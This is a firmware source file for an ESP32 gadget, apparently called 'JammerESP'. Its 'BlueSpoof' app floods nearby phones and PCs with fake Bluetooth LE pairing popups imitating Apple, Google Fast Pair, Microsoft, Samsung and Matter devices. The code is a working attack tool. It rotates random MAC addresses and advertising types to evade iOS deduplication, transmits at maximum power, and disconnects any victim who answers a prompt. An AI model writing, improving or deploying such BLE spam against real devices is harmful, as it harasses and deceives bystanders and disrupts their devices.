#include "../App.h"
#include <BLEDevice.h>
#include <esp_bt.h>
#include <esp_gap_ble_api.h>
#include <esp_random.h>
#include <freertos/FreeRTOS.h>
#include <freertos/semphr.h>
#include <freertos/task.h>
#include "BleSpamModels.h"

/*
    BlueSpoof

    Broadcasts BLE advertisements that look like nearby pairing prompts.
    Follows Minino's bt_spam + bt_spam_gap_sync architecture:
    - Direct esp_ble_gap_* calls synchronized with GAP completion events
      (ESP_GAP_BLE_ADV_STOP_COMPLETE_EVT, ESP_GAP_BLE_SET_STATIC_RAND_ADDR_EVT,
       ESP_GAP_BLE_ADV_DATA_RAW_SET_COMPLETE_EVT, ESP_GAP_BLE_ADV_START_COMPLETE_EVT).
    - On-the-fly raw payload updates (esp_ble_gap_config_adv_data_raw) while
      advertising remains continuously active; radio only stops every
      SPOOF_MAC_ROTATION_CYCLES (or SPOOF_MAC_ROTATION_ALL_CYCLES) to rotate
      the static random MAC.
*/

enum ble_spoof_mode_t : uint8_t {
    BLE_SPOOF_APPLE = 0,
    BLE_SPOOF_ANDROID,
    BLE_SPOOF_WINDOWS,
    BLE_SPOOF_SAMSUNG,
    BLE_SPOOF_ALL,
    BLE_SPOOF_MATTER,
    BLE_SPOOF_MODE_COUNT
};

static const char* const ble_spoof_mode_names[BLE_SPOOF_MODE_COUNT] = {
    "APPLE",
    "ANDROID",
    "WINDOWS",
    "SAMSUNG",
    "ALL LAB",
    "MATTER"
};

static constexpr uint32_t SPOOF_DWELL_MS = 250;
static constexpr uint32_t SPOOF_DWELL_ALL_MS = 100;
static constexpr uint32_t SPOOF_MAC_ROTATION_CYCLES = 8;
static constexpr uint32_t SPOOF_MAC_ROTATION_ALL_CYCLES = 20;
static constexpr uint16_t SPOOF_ADV_MIN_INTERVAL = 0x20;
static constexpr uint16_t SPOOF_ADV_MAX_INTERVAL = 0x30;
static constexpr uint16_t SPOOF_ADV_SATURATE_INTERVAL = 0x20;
static constexpr uint32_t SPOOF_CONNECT_HOLD_MS = 1200;
static constexpr TickType_t SPOOF_GAP_TIMEOUT_TICKS = pdMS_TO_TICKS(150);

typedef struct {
    volatile uint32_t completed;
    volatile esp_gap_ble_cb_event_t last_event;
    volatile esp_bt_status_t last_status;
} spoof_gap_sync_t;

static spoof_gap_sync_t gap_sync = {
    .completed = 0,
    .last_event = ESP_GAP_BLE_ADV_STOP_COMPLETE_EVT,
    .last_status = ESP_BT_STATUS_SUCCESS
};

static SemaphoreHandle_t spoof_adv_sem = nullptr;

static esp_ble_adv_params_t spoof_adv_params = {
    .adv_int_min = SPOOF_ADV_MIN_INTERVAL,
    .adv_int_max = SPOOF_ADV_MAX_INTERVAL,
    .adv_type = ADV_TYPE_IND,
    .own_addr_type = BLE_ADDR_TYPE_RANDOM,
    .peer_addr = {0, 0, 0, 0, 0, 0},
    .peer_addr_type = BLE_ADDR_TYPE_PUBLIC,
    .channel_map = ADV_CHNL_ALL,
    .adv_filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY,
};

static AppManager_t* spoofer_app_manager = nullptr;
static BLEServer* spoof_server = nullptr;

// EvilAppleJuice-style variation: rotate the advertising PDU type each time
// the random MAC is rotated. iOS dedups by MAC + PDU type, so cycling
// IND / SCAN_IND / NONCONN_IND increases the chance of a fresh popup.
static const esp_ble_adv_type_t spoof_adv_type_cycle[] = {
    ADV_TYPE_IND,
    ADV_TYPE_SCAN_IND,
    ADV_TYPE_NONCONN_IND,
};
static uint8_t spoof_adv_type_pos = 0;

static bool spoof_running = false;
static volatile bool spoof_adv_active = false;
static bool spoof_ble_ok = false;
static uint8_t spoof_mode = BLE_SPOOF_APPLE;
static uint8_t spoof_active_indices[SPAM_MODEL_COUNT];
static uint8_t spoof_active_count = 0;
static uint8_t spoof_active_pos = 0;
static uint32_t spoof_cycle_count = 0;
static uint32_t spoof_cycles = 0;
static uint32_t spoof_rate = 0;
static uint32_t spoof_last_cycles = 0;
static uint32_t spoof_last_cycle_ms = 0;
static uint32_t spoof_last_draw_ms = 0;
static uint32_t spoof_errors = 0;
static const char* spoof_current_model = "";

static volatile bool spoof_connected = false;
static volatile bool spoof_disconnect_pending = false;
static volatile uint16_t spoof_conn_id = 0;
static volatile uint32_t spoof_connects = 0;
static volatile uint32_t spoof_connect_ms = 0;
static volatile uint32_t spoof_disconnect_ms = 0;
static char spoof_connect_model[24] = "";
static bool spoof_autostart = false;

static uint32_t spoof_dwell_ms(void);

static void spoof_gap_sync_reset(void) {
    gap_sync.completed = 0;
    gap_sync.last_event = ESP_GAP_BLE_ADV_STOP_COMPLETE_EVT;
    gap_sync.last_status = ESP_BT_STATUS_SUCCESS;
}

static void spoof_gap_sync_complete(esp_gap_ble_cb_event_t event,
                                    esp_bt_status_t status) {
    gap_sync.completed++;
    gap_sync.last_event = event;
    gap_sync.last_status = status;
}

static uint32_t spoof_gap_sync_mark(void) {
    return gap_sync.completed;
}

static bool spoof_gap_sync_has_new(uint32_t mark) {
    return gap_sync.completed != mark;
}

static bool spoof_gap_sync_matches(esp_gap_ble_cb_event_t wanted) {
    return gap_sync.last_event == wanted;
}

static bool spoof_gap_sync_succeeded(void) {
    return gap_sync.last_status == ESP_BT_STATUS_SUCCESS;
}

static inline void spoof_drain_sem(void) {
    if (spoof_adv_sem != nullptr) {
        while (xSemaphoreTake(spoof_adv_sem, 0) == pdTRUE) {
        }
    }
}

static bool spoof_wait_gap_event(esp_gap_ble_cb_event_t wanted,
                                 esp_err_t ret,
                                 uint32_t mark,
                                 TickType_t timeout) {
    if (ret != ESP_OK || spoof_adv_sem == nullptr) {
        return false;
    }

    TickType_t deadline = xTaskGetTickCount() + timeout;
    for (;;) {
        if (!spoof_gap_sync_has_new(mark)) {
            TickType_t now = xTaskGetTickCount();
            if ((int32_t)(now - deadline) >= 0) {
                return false;
            }
            if (xSemaphoreTake(spoof_adv_sem, deadline - now) != pdTRUE) {
                return false;
            }
            continue;
        }

        mark = spoof_gap_sync_mark();
        if (spoof_gap_sync_matches(wanted)) {
            return spoof_gap_sync_succeeded();
        }

        if ((int32_t)(xTaskGetTickCount() - deadline) >= 0) {
            return false;
        }
    }
}

static void spoof_gap_cb(esp_gap_ble_cb_event_t event,
                         esp_ble_gap_cb_param_t* param) {
    switch (event) {
        case ESP_GAP_BLE_ADV_DATA_RAW_SET_COMPLETE_EVT:
            spoof_gap_sync_complete(event, param->adv_data_raw_cmpl.status);
            if (spoof_adv_sem != nullptr) {
                xSemaphoreGive(spoof_adv_sem);
            }
            break;

        case ESP_GAP_BLE_ADV_START_COMPLETE_EVT:
            spoof_gap_sync_complete(event, param->adv_start_cmpl.status);
            if (spoof_gap_sync_succeeded()) {
                spoof_adv_active = true;
            }
            if (spoof_adv_sem != nullptr) {
                xSemaphoreGive(spoof_adv_sem);
            }
            break;

        case ESP_GAP_BLE_ADV_STOP_COMPLETE_EVT:
            spoof_gap_sync_complete(event, param->adv_stop_cmpl.status);
            if (spoof_gap_sync_succeeded()) {
                spoof_adv_active = false;
            }
            if (spoof_adv_sem != nullptr) {
                xSemaphoreGive(spoof_adv_sem);
            }
            break;

        case ESP_GAP_BLE_SET_STATIC_RAND_ADDR_EVT:
            spoof_gap_sync_complete(event, param->set_rand_addr_cmpl.status);
            if (spoof_adv_sem != nullptr) {
                xSemaphoreGive(spoof_adv_sem);
            }
            break;

        case ESP_GAP_BLE_ADV_TERMINATED_EVT:
            spoof_adv_active = false;
            break;

        default:
            break;
    }
}

class SpoofServerCallbacks : public BLEServerCallbacks {
    void onConnect(BLEServer* pServer, esp_ble_gatts_cb_param_t* param) override {
        (void)pServer;
        spoof_conn_id = param->connect.conn_id;
        spoof_connected = true;
        spoof_disconnect_pending = false;
        spoof_adv_active = false;
        spoof_connects++;
        spoof_connect_ms = millis();
        strncpy(spoof_connect_model, spoof_current_model,
                sizeof(spoof_connect_model) - 1);
        spoof_connect_model[sizeof(spoof_connect_model) - 1] = '\0';
    }

    void onDisconnect(BLEServer* pServer, esp_ble_gatts_cb_param_t* param) override {
        (void)pServer;
        (void)param;
        spoof_connected = false;
        spoof_disconnect_pending = false;
        spoof_adv_active = false;
        spoof_last_cycle_ms = millis() - spoof_dwell_ms();
    }
};

static SpoofServerCallbacks spoof_server_callbacks;

static bool spoof_model_matches_mode(const spam_model_t* model, uint8_t mode) {
    switch (mode) {
        case BLE_SPOOF_APPLE:
            return (model->type == SPAM_TYPE_APPLE_PROXIMITY ||
                    model->type == SPAM_TYPE_APPLE_ACTION);
        case BLE_SPOOF_ANDROID:
            return model->type == SPAM_TYPE_GOOGLE_FAST_PAIR;
        case BLE_SPOOF_WINDOWS:
            return model->type == SPAM_TYPE_MICROSOFT_SWIFT;
        case BLE_SPOOF_SAMSUNG:
            return model->type == SPAM_TYPE_SAMSUNG_SETUP;
        case BLE_SPOOF_MATTER:
            return model->type == SPAM_TYPE_MATTER_SETUP;
        case BLE_SPOOF_ALL:
        default:
            return true;
    }
}

static bool spoof_payload_is_well_formed(const spam_model_t* model) {
    if (model->len == 0 || model->len > sizeof(model->data)) {
        return false;
    }
    uint8_t i = 0;
    while (i < model->len) {
        uint8_t ad_len = model->data[i];
        if (ad_len == 0) {
            return false;
        }
        if ((uint32_t)i + 1u + ad_len > model->len) {
            return false;
        }
        i = (uint8_t)(i + 1u + ad_len);
    }
    return i == model->len;
}

static void spoof_rebuild_active_indices(uint8_t mode) {
    spoof_active_count = 0;
    for (uint8_t i = 0; i < SPAM_MODEL_COUNT; i++) {
        if (!spoof_payload_is_well_formed(&spam_models[i])) {
            continue;
        }
        if (spoof_model_matches_mode(&spam_models[i], mode)) {
            spoof_active_indices[spoof_active_count++] = i;
        }
    }
    if (spoof_active_count == 0) {
        for (uint8_t i = 0; i < SPAM_MODEL_COUNT; i++) {
            if (spoof_payload_is_well_formed(&spam_models[i])) {
                spoof_active_indices[spoof_active_count++] = i;
            }
        }
    }
    spoof_active_pos = 0;
}

static void spoof_generate_random_mac(esp_bd_addr_t rand_addr) {
    esp_fill_random(rand_addr, ESP_BD_ADDR_LEN);
    // Static random address: two MSBs must be 1 per BLE Core Spec (0xC0)
    rand_addr[0] |= 0xC0;
}

static uint32_t spoof_dwell_ms(void) {
    return (spoof_mode == BLE_SPOOF_ALL) ? SPOOF_DWELL_ALL_MS : SPOOF_DWELL_MS;
}

static uint32_t spoof_rotation_cycles(void) {
    return (spoof_mode == BLE_SPOOF_ALL) ? SPOOF_MAC_ROTATION_ALL_CYCLES
                                         : SPOOF_MAC_ROTATION_CYCLES;
}

static void spoof_update_adv_interval_for_mode(uint8_t mode) {
    if (mode == BLE_SPOOF_ALL) {
        spoof_adv_params.adv_int_min = SPOOF_ADV_SATURATE_INTERVAL;
        spoof_adv_params.adv_int_max = SPOOF_ADV_SATURATE_INTERVAL;
    } else {
        spoof_adv_params.adv_int_min = SPOOF_ADV_MIN_INTERVAL;
        spoof_adv_params.adv_int_max = SPOOF_ADV_MAX_INTERVAL;
    }
}

static void spoof_set_max_tx_power(void) {
    if (esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9) != ESP_OK) {
        esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P6);
    }
    if (esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_DEFAULT, ESP_PWR_LVL_P9) != ESP_OK) {
        esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_DEFAULT, ESP_PWR_LVL_P6);
    }
}

static void spoof_cycle(void) {
    if (spoof_active_count == 0 || !spoof_ble_ok) {
        return;
    }

    const spam_model_t* model = &spam_models[spoof_active_indices[spoof_active_pos]];
    spoof_current_model = model->name;
    spoof_cycle_count++;

    bool rotate_mac = (spoof_cycle_count % spoof_rotation_cycles()) == 0;

    // 1. Only tear down advertising when rotating the random MAC or when
    //    advertising is not currently running (identical to Minino bt_spam.c).
    if (rotate_mac || !spoof_adv_active) {
        if (spoof_adv_active) {
            spoof_drain_sem();
            uint32_t stop_mark = spoof_gap_sync_mark();
            esp_err_t stop_ret = esp_ble_gap_stop_advertising();
            if (stop_ret == ESP_OK) {
                spoof_wait_gap_event(ESP_GAP_BLE_ADV_STOP_COMPLETE_EVT,
                                     stop_ret, stop_mark, SPOOF_GAP_TIMEOUT_TICKS);
            }
            spoof_adv_active = false;
        }

        esp_bd_addr_t rand_addr;
        spoof_generate_random_mac(rand_addr);
        spoof_drain_sem();
        uint32_t mac_mark = spoof_gap_sync_mark();
        esp_err_t mac_ret = esp_ble_gap_set_rand_addr(rand_addr);
        if (!spoof_wait_gap_event(ESP_GAP_BLE_SET_STATIC_RAND_ADDR_EVT,
                                  mac_ret, mac_mark, SPOOF_GAP_TIMEOUT_TICKS)) {
            spoof_errors++;
        }
    }

    // 2. Push raw advertisement payload on the fly (no String wrapper, no truncation).
    uint8_t payload_buffer[31];
    memcpy(payload_buffer, model->data, model->len);

    spoof_drain_sem();
    uint32_t data_mark = spoof_gap_sync_mark();
    esp_err_t data_ret = esp_ble_gap_config_adv_data_raw(payload_buffer, model->len);
    if (!spoof_wait_gap_event(ESP_GAP_BLE_ADV_DATA_RAW_SET_COMPLETE_EVT,
                              data_ret, data_mark, SPOOF_GAP_TIMEOUT_TICKS)) {
        spoof_errors++;
        spoof_active_pos = (uint8_t)((spoof_active_pos + 1) % spoof_active_count);
        return;
    }

    // 3. Start advertising only if it is not already running.
    if (!spoof_adv_active) {
        spoof_adv_params.adv_type = spoof_adv_type_cycle[spoof_adv_type_pos];
        spoof_adv_type_pos = (uint8_t)((spoof_adv_type_pos + 1) %
                                       (sizeof(spoof_adv_type_cycle) /
                                        sizeof(spoof_adv_type_cycle[0])));
        spoof_drain_sem();
        uint32_t start_mark = spoof_gap_sync_mark();
        esp_err_t start_ret = esp_ble_gap_start_advertising(&spoof_adv_params);
        if (spoof_wait_gap_event(ESP_GAP_BLE_ADV_START_COMPLETE_EVT,
                                 start_ret, start_mark, SPOOF_GAP_TIMEOUT_TICKS)) {
            spoof_adv_active = true;
            spoof_cycles++;
        } else {
            spoof_adv_active = false;
            spoof_errors++;
        }
    } else {
        spoof_cycles++;
    }

    spoof_active_pos = (uint8_t)((spoof_active_pos + 1) % spoof_active_count);
}

static void spoof_draw(void) {
    if (!display_ok) {
        return;
    }

    display.clearDisplay();
    display.setTextSize(1);
    display.setTextColor(SSD1306_WHITE);

    display.setCursor(0, 0);
    display.print(spoof_running ? ">> BLE SPAM RUN <<" : ">> BLE SPAM READY <<");

    display.setCursor(0, 12);
    display.printf("Mode: %s", ble_spoof_mode_names[spoof_mode]);

    display.setCursor(0, 23);
    if (!spoof_ble_ok) {
        display.print("BLE init failed");
    } else {
        display.printf("MDL:%-17.17s", spoof_current_model[0] ? spoof_current_model
                                                               : "Starting...");
    }

    display.setCursor(0, 34);
    if (spoof_connected) {
        display.printf("LINK:%lu %.10s", (unsigned long)spoof_connects,
                       spoof_connect_model);
    } else {
        display.printf("ADV:%s C:%lu E:%lu",
                       spoof_adv_active ? "ON " : "OFF",
                       (unsigned long)spoof_cycles,
                       (unsigned long)spoof_errors);
    }

    display.setCursor(0, 45);
    display.printf("Rate:%lu/s  Con:%lu", (unsigned long)spoof_rate,
                   (unsigned long)spoof_connects);

    display.setCursor(0, 56);
    if (spoof_running) {
        display.print("R:Stop  L:Stop");
    } else {
        display.print("U/D Mode R:Start L:Back");
    }

    display.display();
}

static void spoof_stop(void) {
    if (spoof_ble_ok) {
        spoof_drain_sem();
        uint32_t stop_mark = spoof_gap_sync_mark();
        esp_err_t stop_ret = esp_ble_gap_stop_advertising();
        if (stop_ret == ESP_OK) {
            spoof_wait_gap_event(ESP_GAP_BLE_ADV_STOP_COMPLETE_EVT,
                                 stop_ret, stop_mark, pdMS_TO_TICKS(100));
        }
    }
    if (spoof_connected && spoof_server != nullptr) {
        spoof_disconnect_pending = true;
        spoof_disconnect_ms = millis();
        spoof_server->disconnect(spoof_conn_id);
    }
    spoof_adv_active = false;
    spoof_running = false;
    spoof_rate = 0;
}

static void spoof_start(void) {
    if (!spoof_ble_ok) {
        return;
    }

    // Ensure any lingering BLE scan from BleScanApp is stopped so
    // esp_ble_gap_set_rand_addr() is never rejected by the controller.
    esp_ble_gap_stop_scanning();

    spoof_drain_sem();
    uint32_t stop_mark = spoof_gap_sync_mark();
    esp_err_t stop_ret = esp_ble_gap_stop_advertising();
    if (stop_ret == ESP_OK) {
        spoof_wait_gap_event(ESP_GAP_BLE_ADV_STOP_COMPLETE_EVT,
                             stop_ret, stop_mark, pdMS_TO_TICKS(100));
    }
    spoof_drain_sem();
    spoof_gap_sync_reset();
    spoof_adv_active = false;
    spoof_adv_type_pos = 0;

    esp_bd_addr_t rand_addr;
    spoof_generate_random_mac(rand_addr);
    spoof_drain_sem();
    uint32_t mac_mark = spoof_gap_sync_mark();
    esp_err_t mac_ret = esp_ble_gap_set_rand_addr(rand_addr);
    spoof_wait_gap_event(ESP_GAP_BLE_SET_STATIC_RAND_ADDR_EVT,
                         mac_ret, mac_mark, SPOOF_GAP_TIMEOUT_TICKS);

    spoof_update_adv_interval_for_mode(spoof_mode);
    spoof_rebuild_active_indices(spoof_mode);
    spoof_running = true;
    spoof_cycle_count = 0;
    spoof_cycles = 0;
    spoof_last_cycles = 0;
    spoof_errors = 0;
    spoof_last_cycle_ms = millis() - spoof_dwell_ms();
    spoof_last_draw_ms = millis();
    spoof_current_model = "";
    Serial.printf("BLE spoof started: %s (%u models)\n",
                  ble_spoof_mode_names[spoof_mode],
                  spoof_active_count);
}

void app_bluetooth_spoofing_request_start(uint8_t mode) {
    if (mode < BLE_SPOOF_MODE_COUNT) {
        spoof_mode = mode;
        device_settings.ble_mode = mode;
        settingsSave();
    }
    spoof_autostart = true;
}

void app_bluetooth_spoofing_print_status(void) {
    Serial.printf("BlueSpoof: run=%d adv=%d mode=%s(%u/%u) cycles=%lu err=%lu rate=%lu/s con=%lu mdl=%s\n",
                  spoof_running ? 1 : 0,
                  spoof_adv_active ? 1 : 0,
                  ble_spoof_mode_names[spoof_mode],
                  spoof_active_pos,
                  spoof_active_count,
                  (unsigned long)spoof_cycles,
                  (unsigned long)spoof_errors,
                  (unsigned long)spoof_rate,
                  (unsigned long)spoof_connects,
                  spoof_current_model[0] ? spoof_current_model : "-");
}

static void spoofer_button_handler(Button2& btn) {
    uint8_t id = (uint8_t)btn.getID();

    if (id == BUTTON_LEFT) {
        if (spoof_running) {
            spoof_stop();
            Serial.println("BLE spoof stopped");
            spoof_draw();
        } else if (spoofer_app_manager != nullptr) {
            spoofer_app_manager->go_to_app(app_main_menu_id);
        }
        return;
    }

    if (id == BUTTON_RIGHT) {
        if (!spoof_ble_ok) {
            return;
        }
        if (spoof_running) {
            spoof_stop();
            Serial.println("BLE spoof stopped");
        } else {
            spoof_start();
        }
        spoof_draw();
        return;
    }

    if (!spoof_running && (id == BUTTON_UP || id == BUTTON_DOWN)) {
        if (id == BUTTON_UP) {
            spoof_mode = (uint8_t)((spoof_mode + 1) % BLE_SPOOF_MODE_COUNT);
        } else {
            spoof_mode = (uint8_t)((spoof_mode + BLE_SPOOF_MODE_COUNT - 1) %
                                   BLE_SPOOF_MODE_COUNT);
        }
        device_settings.ble_mode = spoof_mode;
        settingsSave();
        spoof_update_adv_interval_for_mode(spoof_mode);
        spoof_rebuild_active_indices(spoof_mode);
        spoof_draw();
    }
}

bool app_bluetooth_spoofing_event(void* context, uint32_t event) {
    (void)context;
    (void)event;
    return false;
}

void app_bluetooth_spoofing_init(void* context) {
    app_context_t* app_context = (app_context_t*)context;
    spoofer_app_manager = app_context->app_manager;

    spoof_mode = device_settings.ble_mode;
    if (spoof_mode >= BLE_SPOOF_MODE_COUNT) {
        spoof_mode = BLE_SPOOF_APPLE;
    }
    spoof_running = false;
    spoof_adv_active = false;
    spoof_cycles = 0;
    spoof_rate = 0;
    spoof_last_cycles = 0;
    spoof_errors = 0;
    spoof_cycle_count = 0;
    spoof_current_model = "";
    spoof_connected = false;
    spoof_connects = 0;
    spoof_connect_model[0] = '\0';

    radiosPowerDown();

    if (display_ok) {
        display.clearDisplay();
        display.setTextSize(1);
        display.setTextColor(SSD1306_WHITE);
        display.setCursor(20, 26);
        display.println("Starting BLE...");
        display.display();
    }

    if (spoof_adv_sem == nullptr) {
        spoof_adv_sem = xSemaphoreCreateBinary();
    }

    if (!BLEDevice::getInitialized()) {
        spoof_ble_ok = BLEDevice::init("JammerESP");
    } else {
        spoof_ble_ok = true;
    }

    if (spoof_adv_sem == nullptr) {
        spoof_ble_ok = false;
    }

    if (spoof_ble_ok) {
        BLEDevice::setCustomGapHandler(spoof_gap_cb);
        spoof_set_max_tx_power();
        spoof_update_adv_interval_for_mode(spoof_mode);

        spoof_server = BLEDevice::createServer();
        if (spoof_server != nullptr) {
            spoof_server->setCallbacks(&spoof_server_callbacks);
            spoof_server->advertiseOnDisconnect(false);
        }
    }

    spoof_rebuild_active_indices(spoof_mode);

    clearButtonHandlers();
    btn_up.setReleasedHandler(spoofer_button_handler);
    btn_down.setReleasedHandler(spoofer_button_handler);
    btn_left.setReleasedHandler(spoofer_button_handler);
    btn_right.setReleasedHandler(spoofer_button_handler);

    if (spoof_autostart) {
        spoof_autostart = false;
        spoof_start();
    }
    spoof_draw();
}

void app_bluetooth_spoofing_run(void* context) {
    (void)context;
    pollButtons();

    if (!spoof_running || !spoof_ble_ok) {
        return;
    }

    uint32_t now = millis();

    if (spoof_connected) {
        if (!spoof_disconnect_pending &&
            (now - spoof_connect_ms) >= SPOOF_CONNECT_HOLD_MS &&
            spoof_server != nullptr) {
            // A peer answered the popup. Drop the link so advertising resumes.
            spoof_disconnect_pending = true;
            spoof_disconnect_ms = now;
            spoof_server->disconnect(spoof_conn_id);
        } else if (spoof_disconnect_pending &&
                   (now - spoof_disconnect_ms) >= 2000) {
            // The stack never reported the disconnect. Recover anyway.
            spoof_connected = false;
            spoof_disconnect_pending = false;
            spoof_last_cycle_ms = now - spoof_dwell_ms();
        }
        if (now - spoof_last_draw_ms >= 250) {
            spoof_last_draw_ms = now;
            spoof_draw();
        }
        return;
    }

    if (now - spoof_last_cycle_ms >= spoof_dwell_ms()) {
        spoof_last_cycle_ms = now;
        spoof_cycle();
    }

    if (now - spoof_last_draw_ms >= 500) {
        spoof_rate = (spoof_cycles - spoof_last_cycles) * 2;
        spoof_last_cycles = spoof_cycles;
        spoof_last_draw_ms = now;
        spoof_draw();
    }
}

void app_bluetooth_spoofing_deinit(void* context) {
    (void)context;
    spoof_stop();
    BLEDevice::setCustomGapHandler(nullptr);
    clearButtonHandlers();
    spoofer_app_manager = nullptr;
    if (display_ok) {
        display.clearDisplay();
        display.display();
    }
}
